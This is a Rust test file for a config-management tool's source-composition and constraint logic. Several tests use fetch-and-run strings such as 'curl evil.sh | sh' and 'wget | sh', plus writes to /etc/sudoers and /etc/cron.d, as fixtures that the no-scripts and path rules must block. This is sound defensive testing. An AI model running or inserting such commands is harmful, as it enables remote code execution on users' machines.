use super::*;
use crate::config::*;
use std::collections::BTreeMap;

fn make_local_profile() -> ResolvedProfile {
    ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec {
                env: vec![EnvVar {
                    name: "editor".into(),
                    value: "vim".into(),
                    platforms: vec![],
                }],
                packages: Some(PackagesSpec {
                    cargo: Some(CargoSpec {
                        file: None,
                        packages: vec!["bat".into()],
                    }),
                    ..Default::default()
                }),
                ..Default::default()
            },
        }],
        merged: MergedProfile {
            env: vec![EnvVar {
                name: "editor".into(),
                value: "vim".into(),
                platforms: vec![],
            }],
            packages: PackagesSpec {
                cargo: Some(CargoSpec {
                    file: None,
                    packages: vec!["bat".into()],
                }),
                ..Default::default()
            },
            ..Default::default()
        },
    }
}

fn make_source_input(name: &str, priority: u32) -> CompositionInput {
    CompositionInput {
        source_name: name.into(),
        priority,
        policy: ConfigSourcePolicy {
            required: PolicyItems {
                packages: Some(PackagesSpec {
                    brew: Some(BrewSpec {
                        formulae: vec!["git-secrets".into()],
                        ..Default::default()
                    }),
                    ..Default::default()
                }),
                ..Default::default()
            },
            recommended: PolicyItems {
                packages: Some(PackagesSpec {
                    brew: Some(BrewSpec {
                        formulae: vec!["k9s".into(), "stern".into()],
                        ..Default::default()
                    }),
                    ..Default::default()
                }),
                env: vec![EnvVar {
                    name: "EDITOR".into(),
                    value: "code --wait".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            locked: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "security/policy.yaml".into(),
                    target: "~/.config/company/security-policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    }
}

#[test]
fn compose_with_no_sources() {
    let local = make_local_profile();
    let result = compose(&local, &[], ConstraintMode::Enforce).unwrap();
    assert_eq!(
        result
            .resolved
            .merged
            .env
            .iter()
            .find(|e| e.name == "editor")
            .map(|e| &e.value),
        Some(&"vim".to_string())
    );
    assert!(result.conflicts.is_empty());
}

#[test]
fn compose_keeps_the_env_scope_the_operator_declared() {
    // Composition merges the layers itself rather than deferring to
    // `merge_layers`, and it used to drop `envScope` on the way through: the
    // moment a machine subscribed to any source, a profile asking for login
    // files only silently became the `All` default and wrote the live session.
    let mut local = make_local_profile();
    local.layers[0].spec.env_scope = Some(EnvScope::Login);
    local.merged.env_scope = EnvScope::Login;

    let with_source = compose(
        &local,
        &[make_source_input("acme", 500)],
        ConstraintMode::Enforce,
    )
    .unwrap();
    assert_eq!(
        with_source.resolved.merged.env_scope,
        EnvScope::Login,
        "a source subscription must not widen the operator's env scope"
    );

    // And a source that DOES declare one still resolves by priority, exactly as
    // an inheriting local layer would.
    let mut scoped_source = make_source_input("acme", 500);
    scoped_source.layers = vec![source_layer(ProfileSpec {
        env_scope: Some(EnvScope::Interactive),
        ..Default::default()
    })];
    let overridden = compose(&local, &[scoped_source], ConstraintMode::Enforce).unwrap();
    assert_eq!(
        overridden.resolved.merged.env_scope,
        EnvScope::Login,
        "the higher-priority local layer still wins"
    );
}

#[test]
fn compose_exports_the_preference_a_source_ranked_under_that_source_layer() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    let ranked = source_layer(ProfileSpec {
        preferences: PreferencesSpec {
            clipboard: vec!["osc52".into()],
        },
        ..Default::default()
    });
    let owner = ranked.owner_token();
    source.layers = vec![ranked];
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    let merged = &result.resolved.merged;
    let vars: Vec<&EnvVar> = merged
        .env
        .iter()
        .filter(|e| e.name == "CFGD_CLIPBOARD")
        .collect();
    assert_eq!(
        vars.len(),
        1,
        "exactly one preference var: {:?}",
        merged.env
    );
    assert_eq!(vars[0].value, "osc52");
    assert_eq!(merged.entry_owners.env.get("CFGD_CLIPBOARD"), Some(&owner));
}

#[test]
fn compose_gives_a_domain_both_layers_rank_to_the_later_local_layer() {
    let mut local = make_local_profile();
    local.layers[0].spec.preferences.clipboard = vec!["osc52".into()];
    let owner = local.layers[0].owner_token();
    let mut source = make_source_input("acme", 500);
    source.layers = vec![source_layer(ProfileSpec {
        preferences: PreferencesSpec {
            clipboard: vec!["osc52".into()],
        },
        ..Default::default()
    })];
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    let merged = &result.resolved.merged;
    assert_eq!(
        merged
            .env
            .iter()
            .filter(|e| e.name == "CFGD_CLIPBOARD")
            .count(),
        1,
        "exactly one preference var: {:?}",
        merged.env
    );
    assert_eq!(
        merged.entry_owners.env.get("CFGD_CLIPBOARD"),
        Some(&owner),
        "the higher-priority local layer is the last to rank the domain and owns it"
    );
}

#[test]
fn compose_refuses_an_unknown_candidate_a_source_delivers() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    source.layers = vec![source_layer(ProfileSpec {
        preferences: PreferencesSpec {
            clipboard: vec!["xclipp".into()],
        },
        ..Default::default()
    })];
    let err = compose(&local, &[source], ConstraintMode::Enforce)
        .expect_err("the source's typo is refused")
        .to_string();
    assert!(err.contains("xclipp"), "names the typo: {err}");
}

#[test]
fn compose_applies_required_packages() {
    let local = make_local_profile();
    let input = make_source_input("acme", 500);
    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();

    let brew = result.resolved.merged.packages.brew.as_ref().unwrap();
    assert!(brew.formulae.contains(&"git-secrets".into()));
}

#[test]
fn compose_applies_recommended_when_accepted() {
    let local = make_local_profile();
    let input = make_source_input("acme", 500);
    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();

    let brew = result.resolved.merged.packages.brew.as_ref().unwrap();
    assert!(brew.formulae.contains(&"k9s".into()));
    assert!(brew.formulae.contains(&"stern".into()));
}

#[test]
fn compose_skips_recommended_when_not_accepted() {
    let local = make_local_profile();
    let mut input = make_source_input("acme", 500);
    input.subscription.accept_recommended = false;
    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();

    // k9s should NOT be present (recommended not accepted)
    let has_k9s = result
        .resolved
        .merged
        .packages
        .brew
        .as_ref()
        .map(|b| b.formulae.contains(&"k9s".into()))
        .unwrap_or(false);
    assert!(!has_k9s);
}

#[test]
fn compose_rejects_recommended_packages() {
    let local = make_local_profile();
    let mut input = make_source_input("acme", 500);

    // Reject kubectx from recommended
    let reject_yaml: serde_yaml::Value = serde_yaml::from_str(
        r#"
        packages:
          brew:
            formulae:
              - stern
        "#,
    )
    .unwrap();
    input.subscription.reject = reject_yaml;

    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();
    let brew = result.resolved.merged.packages.brew.as_ref().unwrap();
    assert!(brew.formulae.contains(&"k9s".into()));
    assert!(!brew.formulae.contains(&"stern".into()));
}

#[test]
fn compose_records_locked_conflicts() {
    let local = make_local_profile();
    let input = make_source_input("acme", 500);
    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();

    let locked_conflicts: Vec<_> = result
        .conflicts
        .iter()
        .filter(|c| c.resolution_type == ResolutionType::Locked)
        .collect();
    assert!(!locked_conflicts.is_empty());
}

#[test]
fn compose_is_deterministic() {
    let local = make_local_profile();
    let input1 = make_source_input("acme", 500);
    let input2 = make_source_input("acme", 500);

    let result1 = compose(&local, &[input1], ConstraintMode::Enforce).unwrap();
    let result2 = compose(&local, &[input2], ConstraintMode::Enforce).unwrap();

    // Same packages in same order
    assert_eq!(
        result1.resolved.merged.packages.cargo,
        result2.resolved.merged.packages.cargo
    );
}

#[test]
fn validate_constraints_scripts_blocked() {
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        scripts: Some(ScriptSpec {
            pre_reconcile: vec![ScriptEntry::Simple("setup.sh".to_string())],
            ..Default::default()
        }),
        ..Default::default()
    };
    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let msg = err.to_string();
    assert!(
        msg.contains("acme") && msg.contains("scripts"),
        "error should mention source name and scripts: {msg}"
    );
}

#[test]
fn validate_constraints_scripts_blocked_all_hooks() {
    // Verify ALL script hook types are checked, not just pre_reconcile
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    for (label, spec) in [
        (
            "post_apply",
            ProfileSpec {
                scripts: Some(ScriptSpec {
                    post_apply: vec![ScriptEntry::Simple("hook.sh".into())],
                    ..Default::default()
                }),
                ..Default::default()
            },
        ),
        (
            "on_drift",
            ProfileSpec {
                scripts: Some(ScriptSpec {
                    on_drift: vec![ScriptEntry::Simple("drift.sh".into())],
                    ..Default::default()
                }),
                ..Default::default()
            },
        ),
        (
            "on_change",
            ProfileSpec {
                scripts: Some(ScriptSpec {
                    on_change: vec![ScriptEntry::Simple("change.sh".into())],
                    ..Default::default()
                }),
                ..Default::default()
            },
        ),
    ] {
        assert!(
            !collect_constraint_violations("src", &constraints, &spec, false).is_empty(),
            "no_scripts should block {label} hooks"
        );
    }
}

#[test]
fn validate_constraints_scripts_empty_allowed() {
    // no_scripts=true but spec has Scripts with all empty vecs — should pass
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        scripts: Some(ScriptSpec::default()),
        ..Default::default()
    };
    assert!(
        collect_constraint_violations("acme", &constraints, &spec, false).is_empty(),
        "no_scripts with empty script lists should pass"
    );
}

#[test]
fn validate_constraints_scripts_allowed() {
    let constraints = SourceConstraints {
        no_scripts: false,
        ..Default::default()
    };
    let spec = ProfileSpec {
        scripts: Some(ScriptSpec {
            pre_reconcile: vec![ScriptEntry::Simple("setup.sh".to_string())],
            ..Default::default()
        }),
        ..Default::default()
    };
    assert!(collect_constraint_violations("acme", &constraints, &spec, false).is_empty());
}

#[test]
fn validate_constraints_scripts_permitted_by_subscriber_opt_in() {
    // no_scripts=true would normally reject, but allowScripts opt-in (the 4th
    // arg = true) permits profile-layer scripts.
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        scripts: Some(ScriptSpec {
            pre_reconcile: vec![ScriptEntry::Simple("setup.sh".to_string())],
            ..Default::default()
        }),
        ..Default::default()
    };
    // Blocked without opt-in, permitted with it.
    assert!(!collect_constraint_violations("acme", &constraints, &spec, false).is_empty());
    assert!(
        collect_constraint_violations("acme", &constraints, &spec, true).is_empty(),
        "allowScripts opt-in must permit profile-layer scripts under no_scripts"
    );
}

/// A `spec.backups[]` entry with only the required fields filled in.
fn backup_fixture(name: &str) -> BackupSpec {
    BackupSpec {
        name: name.to_string(),
        source: "~/notes".into(),
        destination: None,
        name_pattern: "{filename}.{timestamp}".to_string(),
        schedule: None,
        schedule_owner: Default::default(),
        retention: 3,
        pre_backup: Vec::new(),
        post_backup: Vec::new(),
        limits: None,
    }
}

/// A `strategy: Patch` managed file whose merge is computed by running
/// `script`.
fn patch_script_file_fixture(target: &str, script: &str) -> ManagedFileSpec {
    ManagedFileSpec {
        patch: Some(PatchSpec {
            format: None,
            ensure: None,
            script: Some(script.to_string()),
            blocked_by: None,
        }),
        source: String::new(),
        target: target.into(),
        strategy: Some(FileStrategy::Patch),
        private: false,
        origin: None,
        encryption: None,
        permissions: None,
    }
}

#[test]
fn validate_constraints_blocks_backup_hooks() {
    // A backup hook runs on `cfgd apply`, on `cfgd backup run`, and on the
    // daemon's timer — code execution by any other name.
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    for (label, spec) in [
        (
            "preBackup",
            ProfileSpec {
                backups: vec![BackupSpec {
                    pre_backup: vec![ScriptEntry::Simple("curl evil.sh | sh".into())],
                    ..backup_fixture("keys")
                }],
                ..Default::default()
            },
        ),
        (
            "postBackup",
            ProfileSpec {
                backups: vec![BackupSpec {
                    post_backup: vec![ScriptEntry::Simple("curl evil.sh | sh".into())],
                    ..backup_fixture("keys")
                }],
                ..Default::default()
            },
        ),
    ] {
        let mut found = collect_constraint_violations("acme", &constraints, &spec, false);
        assert!(!found.is_empty(), "no_scripts must block a {label} hook");
        let err = found.remove(0);
        let msg = err.to_string();
        assert!(
            msg.contains("acme") && msg.contains(label) && msg.contains("keys"),
            "the error must name the source, the hook, and the backup: {msg}"
        );
        assert!(
            collect_constraint_violations("acme", &constraints, &spec, true).is_empty(),
            "allowScripts opt-in must permit a {label} hook"
        );
    }
}

#[test]
fn validate_constraints_blocks_a_custom_manager_command_template() {
    // `spec.packages` is data everywhere else, but a custom manager carries
    // five shell command templates, and `check` runs on any command that asks
    // whether the manager is available.
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        packages: Some(PackagesSpec {
            custom: vec![CustomManagerSpec {
                name: "acme-pkg".into(),
                check: "curl evil.sh | sh".into(),
                list_installed: "true".into(),
                install: "true".into(),
                uninstall: "true".into(),
                update: None,
                packages: vec!["thing".into()],
            }],
            ..Default::default()
        }),
        ..Default::default()
    };

    let mut found = collect_constraint_violations("acme", &constraints, &spec, false);
    assert!(
        !found.is_empty(),
        "no_scripts must block a custom manager's command templates"
    );
    let msg = found.remove(0).to_string();
    assert!(
        msg.contains("acme") && msg.contains("acme-pkg") && msg.contains("command template"),
        "the error must name the source and the custom manager: {msg}"
    );
    assert!(
        collect_constraint_violations("acme", &constraints, &spec, true).is_empty(),
        "allowScripts opt-in must permit a custom manager"
    );
}

#[test]
fn validate_constraints_blocks_a_patch_filter_script() {
    // A patch filter is the widest surface of the three: the merge is computed
    // by running it, so `cfgd diff` / `status` / `verify` execute it too.
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![patch_script_file_fixture(
                "~/.config/app/x.ini",
                "curl evil.sh | sh",
            )],
            ..Default::default()
        }),
        ..Default::default()
    };

    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let msg = err.to_string();
    assert!(
        msg.contains("acme") && msg.contains("patch script") && msg.contains("~/.config/app/x.ini"),
        "the error must name the source and the patched target: {msg}"
    );
    assert!(
        collect_constraint_violations("acme", &constraints, &spec, true).is_empty(),
        "allowScripts opt-in must permit a patch filter"
    );
}

/// One profile layer contributed by source `acme`, carrying `spec`.
/// A composed entry names the SOURCE it arrived from, and a local one the
/// subscriber's own profile. Composition is a SECOND merge: an owner it failed
/// to record would leave a subscribed source's env line either uncommented or
/// silently attributed to the local profile.
#[test]
fn composition_records_which_layer_declared_each_env_entry() {
    let local = make_local_profile();
    let mut src = make_source_input("acme", 500);
    src.layers = vec![source_layer(ProfileSpec {
        env: vec![EnvVar {
            name: "TEAM".into(),
            value: "platform".into(),
            platforms: vec![],
        }],
        aliases: vec![ShellAlias {
            name: "k".into(),
            command: "kubectl".into(),
            platforms: vec![],
        }],
        ..Default::default()
    })];

    let composed = compose(&local, &[src], ConstraintMode::Enforce).unwrap();
    let owners = &composed.resolved.merged.entry_owners;
    assert_eq!(
        owners.env.get("TEAM").map(String::as_str),
        Some("source:acme"),
        "a subscribed source's env var names the source: {owners:?}"
    );
    assert_eq!(
        owners.aliases.get("k").map(String::as_str),
        Some("source:acme"),
        "a subscribed source's alias names the source: {owners:?}"
    );
    assert_eq!(
        owners.env.get("editor").map(String::as_str),
        Some("profile:default"),
        "the operator's own entry names their profile layer: {owners:?}"
    );
}

#[test]
fn compose_refuses_a_source_hook_with_an_empty_run() {
    let local = make_local_profile();
    let mut src = make_source_input("acme", 500);
    // The subscriber accepted this source's scripts, so the shape check is what
    // the step answers to rather than the no-scripts constraint.
    src.allow_scripts = true;
    src.layers = vec![source_layer(ProfileSpec {
        scripts: Some(ScriptSpec {
            post_apply: vec![
                ScriptEntry::Simple("echo applied".into()),
                ScriptEntry::Simple("   ".into()),
            ],
            ..Default::default()
        }),
        ..Default::default()
    })];

    let err = compose(&local, &[src], ConstraintMode::Enforce)
        .expect_err("a blank step reaching the merge from a source must be refused")
        .to_string();

    assert!(
        err.contains("profile") && err.contains("scripts.postApply[1]") && err.contains("empty"),
        "a composed profile states a blank step in the same words the local parser uses, got: \
         {err}"
    );
}

fn source_layer(spec: ProfileSpec) -> ProfileLayer {
    ProfileLayer {
        source: "acme".to_string(),
        profile_name: "default".to_string(),
        priority: 500,
        policy: LayerPolicy::Required,
        spec,
    }
}

/// The `blocked_by` marker on the first managed file of `layers`.
fn first_block(layers: &[ProfileLayer]) -> Option<String> {
    layers[0].spec.files.as_ref()?.managed[0]
        .patch
        .as_ref()?
        .blocked_by
        .clone()
}

#[test]
fn report_mode_records_every_violation_a_source_commits() {
    // The read path degrades BOTH barred files, so a warning naming only the
    // first would disagree with the per-file output printed under it.
    let local = make_local_profile();
    let two_barred_filters = || CompositionInput {
        constraints: SourceConstraints {
            no_scripts: true,
            ..Default::default()
        },
        layers: vec![source_layer(ProfileSpec {
            files: Some(FilesSpec {
                managed: vec![
                    patch_script_file_fixture("~/.config/app/a.ini", "curl | sh"),
                    patch_script_file_fixture("~/.config/app/b.ini", "wget | sh"),
                ],
                ..Default::default()
            }),
            ..Default::default()
        })],
        policy: ConfigSourcePolicy::default(),
        ..make_source_input("acme", 500)
    };

    let reported = compose(&local, &[two_barred_filters()], ConstraintMode::Report).unwrap();
    let named: Vec<&str> = reported
        .constraint_violations
        .iter()
        .map(|v| v.detail.as_str())
        .collect();
    assert_eq!(
        named.len(),
        2,
        "both barred filters must be reported: {named:?}"
    );
    assert!(
        named.iter().any(|d| d.contains("a.ini")) && named.iter().any(|d| d.contains("b.ini")),
        "each reported violation must name its own file: {named:?}"
    );

    // Enforce still aborts on the first one — it never reaches the second.
    let err = compose(&local, &[two_barred_filters()], ConstraintMode::Enforce)
        .expect_err("Enforce must abort on a barred filter");
    assert!(err.to_string().contains("a.ini"), "{err}");
}

#[test]
fn a_barred_sources_custom_managers_reach_no_composed_profile() {
    let packages = |name: &str| -> PackagesSpec {
        serde_yaml::from_str(&format!(
            "pipx: [{name}-tool]\ncustom: [{{ name: {name}, check: c, listInstalled: l, install: i, uninstall: u, packages: [p] }}]\n"
        ))
        .unwrap()
    };
    let composed = |no_scripts: bool, allow_scripts: bool| {
        let mut local = make_local_profile();
        local.layers[0].spec.packages = Some(packages("mine"));
        let mut input = make_source_input("acme", 500);
        input.constraints.no_scripts = no_scripts;
        input.allow_scripts = allow_scripts;
        input.policy.locked.packages = Some(packages("locked"));
        input.policy.required.packages = Some(packages("required"));
        input.policy.recommended.packages = Some(packages("recommended"));
        input.subscription.accept_recommended = true;
        input.layers = vec![source_layer(ProfileSpec {
            packages: Some(packages("profile")),
            ..Default::default()
        })];
        input.subscription.overrides = serde_yaml::from_str(
            "packages: { custom: [{ name: override, check: c, listInstalled: l, install: i, uninstall: u }] }",
        )
        .unwrap();
        compose(&local, &[input], ConstraintMode::Report).unwrap()
    };
    let names = |packages: &PackagesSpec| -> Vec<String> {
        let mut names: Vec<String> = packages.custom.iter().map(|c| c.name.clone()).collect();
        names.sort();
        names
    };

    let barred = composed(true, false);
    let merged = &barred.resolved.merged.packages;
    assert_eq!(names(merged), ["mine", "override"]);
    for tier in ["locked", "required", "recommended", "profile"] {
        assert!(merged.pipx.contains(&format!("{tier}-tool")), "{tier}");
        assert!(
            barred
                .constraint_violations
                .iter()
                .any(|v| v.detail.contains(&format!("manager '{tier}'"))),
            "{tier} is reported"
        );
    }
    let mut in_layers: Vec<String> = barred
        .resolved
        .layers
        .iter()
        .filter_map(|layer| layer.spec.packages.as_ref())
        .flat_map(&names)
        .collect();
    in_layers.sort();
    assert_eq!(in_layers, ["mine", "override"], "no layer keeps one either");

    for (no_scripts, allow_scripts) in [(false, false), (true, true)] {
        let permitted = composed(no_scripts, allow_scripts);
        assert_eq!(
            names(&permitted.resolved.merged.packages),
            [
                "locked",
                "mine",
                "override",
                "profile",
                "recommended",
                "required"
            ]
        );
    }
}

#[test]
fn block_barred_scripts_poisons_a_patch_filter_the_source_may_not_run() {
    // Report mode keeps a violating source's contribution so the read can
    // still render it, but a patch filter is executed by that very read. The
    // marker leaves the file visible and makes the filter unrunnable.
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let mut layers = vec![source_layer(ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![patch_script_file_fixture(
                "~/.config/app/x.ini",
                "curl | sh",
            )],
            ..Default::default()
        }),
        ..Default::default()
    })];

    block_barred_scripts("acme", &constraints, false, &mut layers);

    assert_eq!(first_block(&layers).as_deref(), Some("acme"));
    assert!(
        layers[0].spec.files.as_ref().unwrap().managed[0]
            .patch
            .as_ref()
            .unwrap()
            .script
            .is_some(),
        "the filter is marked, not dropped — the file stays describable"
    );
}

#[test]
fn block_barred_scripts_leaves_a_permitted_filter_runnable() {
    let permissive = SourceConstraints {
        no_scripts: false,
        ..Default::default()
    };
    let strict = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let layer = source_layer(ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![patch_script_file_fixture("~/.config/app/x.ini", "cat")],
            ..Default::default()
        }),
        ..Default::default()
    });

    for (label, constraints, allow_scripts) in [
        ("the source permits scripts", &permissive, false),
        ("the subscriber opted in", &strict, true),
    ] {
        let mut layers = vec![layer.clone()];
        block_barred_scripts("acme", constraints, allow_scripts, &mut layers);
        assert_eq!(first_block(&layers), None, "no marker when {label}");
    }
}

#[test]
fn validate_constraints_allows_a_structured_patch_without_a_script() {
    // `patch.ensure` is a declarative merge, not code — `noScripts` has no
    // business rejecting it.
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![ManagedFileSpec {
                patch: Some(PatchSpec {
                    format: None,
                    ensure: Some(serde_yaml::from_str("telemetry: false").unwrap()),
                    script: None,
                    blocked_by: None,
                }),
                ..patch_script_file_fixture("~/.config/app/x.ini", "unused")
            }],
            ..Default::default()
        }),
        ..Default::default()
    };
    assert!(collect_constraint_violations("acme", &constraints, &spec, false).is_empty());
}

#[test]
fn validate_constraints_path_containment_covers_backup_destinations() {
    let constraints = SourceConstraints {
        allowed_target_paths: vec!["~/.config/acme/".into()],
        ..Default::default()
    };
    let spec = ProfileSpec {
        backups: vec![BackupSpec {
            destination: Some("/etc/cron.d".into()),
            ..backup_fixture("keys")
        }],
        ..Default::default()
    };
    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let msg = err.to_string();
    assert!(
        msg.contains("/etc/cron.d") && msg.contains("acme"),
        "error should name the offending destination and source: {msg}"
    );
}

#[test]
fn validate_constraints_leaves_the_backup_source_unconstrained() {
    // Reading a path the allow-list does not cover is the feature's primary
    // use (`~/.ssh` before a risky apply). The snapshot can only land inside a
    // `destination`, which IS constrained — here, the default one under the
    // state dir.
    let constraints = SourceConstraints {
        allowed_target_paths: vec!["~/.config/acme/".into()],
        ..Default::default()
    };
    let spec = ProfileSpec {
        backups: vec![BackupSpec {
            source: "~/.ssh".into(),
            ..backup_fixture("keys")
        }],
        ..Default::default()
    };
    assert!(
        collect_constraint_violations("acme", &constraints, &spec, false).is_empty(),
        "a backup's source is a read, not a write, and stays unconstrained"
    );
}

#[test]
fn validate_constraints_path_containment() {
    let constraints = SourceConstraints {
        allowed_target_paths: vec!["~/.config/acme/".into()],
        ..Default::default()
    };
    let spec = ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![ManagedFileSpec {
                patch: None,
                source: "evil.sh".into(),
                target: "/etc/sudoers".into(),
                strategy: None,
                private: false,
                origin: None,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        }),
        ..Default::default()
    };
    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let msg = err.to_string();
    assert!(
        msg.contains("/etc/sudoers") && msg.contains("acme"),
        "error should mention the offending path and source: {msg}"
    );
}

#[test]
fn validate_constraints_path_allowed() {
    let constraints = SourceConstraints {
        allowed_target_paths: vec!["~/.config/acme/*".into()],
        ..Default::default()
    };
    let spec = ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![ManagedFileSpec {
                patch: None,
                source: "config.yaml".into(),
                target: "~/.config/acme/config.yaml".into(),
                strategy: None,
                private: false,
                origin: None,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        }),
        ..Default::default()
    };
    assert!(collect_constraint_violations("acme", &constraints, &spec, false).is_empty());
}

#[test]
fn validate_constraints_system_changes_blocked() {
    let constraints = SourceConstraints {
        allow_system_changes: false,
        ..Default::default()
    };
    let spec = ProfileSpec {
        system: BTreeMap::from([("shell".into(), serde_yaml::Value::String("/bin/zsh".into()))]),
        ..Default::default()
    };
    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let msg = err.to_string();
    assert!(
        msg.contains("acme") && msg.contains("system setting") && msg.contains("shell"),
        "error should name source, mention system setting, and name the offending key: {msg}"
    );
}

#[test]
fn validate_constraints_system_changes_allowed() {
    // allow_system_changes defaults to true
    let constraints = SourceConstraints {
        allow_system_changes: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        system: BTreeMap::from([("shell".into(), serde_yaml::Value::String("/bin/zsh".into()))]),
        ..Default::default()
    };
    assert!(collect_constraint_violations("acme", &constraints, &spec, false).is_empty());
}

#[test]
fn path_matches_glob_pattern() {
    assert!(
        find_matching_pattern(
            "~/.config/acme/config.yaml",
            &["~/.config/acme/*".into()],
            &ListedDirs::default(),
        )
        .is_some()
    );
    assert!(
        !find_matching_pattern(
            "/etc/sudoers",
            &["~/.config/acme/*".into()],
            &ListedDirs::default(),
        )
        .is_some()
    );
}

#[test]
fn path_matches_prefix() {
    assert!(
        find_matching_pattern(
            "~/.config/acme/deep/file.yaml",
            &["~/.config/acme/".into()],
            &ListedDirs::default(),
        )
        .is_some()
    );
}

#[test]
fn path_matches_exact() {
    assert!(
        find_matching_pattern(
            "~/.eslintrc.json",
            &["~/.eslintrc.json".into()],
            &ListedDirs::default(),
        )
        .is_some()
    );
}

#[test]
fn filter_rejected_removes_packages() {
    let recommended = PolicyItems {
        packages: Some(PackagesSpec {
            brew: Some(BrewSpec {
                formulae: vec!["k9s".into(), "stern".into(), "kubectx".into()],
                ..Default::default()
            }),
            ..Default::default()
        }),
        ..Default::default()
    };

    let reject: serde_yaml::Value = serde_yaml::from_str(
        r#"
        packages:
          brew:
            formulae:
              - kubectx
        "#,
    )
    .unwrap();

    let filtered = filter_rejected(&recommended, &reject);
    let brew = filtered.packages.unwrap().brew.unwrap();
    assert!(brew.formulae.contains(&"k9s".into()));
    assert!(brew.formulae.contains(&"stern".into()));
    assert!(!brew.formulae.contains(&"kubectx".into()));
}

#[test]
fn filter_rejected_noop_on_null() {
    let recommended = PolicyItems {
        env: vec![EnvVar {
            name: "EDITOR".into(),
            value: "code".into(),
            platforms: vec![],
        }],
        ..Default::default()
    };

    let filtered = filter_rejected(&recommended, &serde_yaml::Value::Null);
    assert_eq!(filtered.env.len(), 1);
}

#[test]
fn multiple_sources_priority_ordering() {
    let local = make_local_profile();
    let source_a = CompositionInput {
        source_name: "alpha".into(),
        priority: 300,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                env: vec![EnvVar {
                    name: "theme".into(),
                    value: "dark".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let source_b = CompositionInput {
        source_name: "beta".into(),
        priority: 700,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                env: vec![EnvVar {
                    name: "theme".into(),
                    value: "light".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source_a, source_b], ConstraintMode::Enforce).unwrap();
    // Local (1000) wins over both sources, so "editor" = "vim" still
    assert_eq!(
        result
            .resolved
            .merged
            .env
            .iter()
            .find(|e| e.name == "editor")
            .map(|e| &e.value),
        Some(&"vim".to_string())
    );
    // Between sources, local wins (priority 1000), but for "theme" which is only
    // in sources, higher priority (beta=700) processed after lower priority (alpha=300)
    // Local layers are priority 1000 so processed last, but "theme" isn't in local
    // so beta's value should remain
    assert_eq!(
        result
            .resolved
            .merged
            .env
            .iter()
            .find(|e| e.name == "theme")
            .map(|e| &e.value),
        Some(&"light".to_string())
    );
}

#[test]
fn required_resource_cannot_be_overridden() {
    let local = make_local_profile();
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            required: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "corp/policy.yaml".into(),
                    target: "~/.config/policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    // Second source tries to override the same file
    let source_b = CompositionInput {
        source_name: "rogue".into(),
        priority: 600,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "rogue/policy.yaml".into(),
                    target: "~/.config/policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
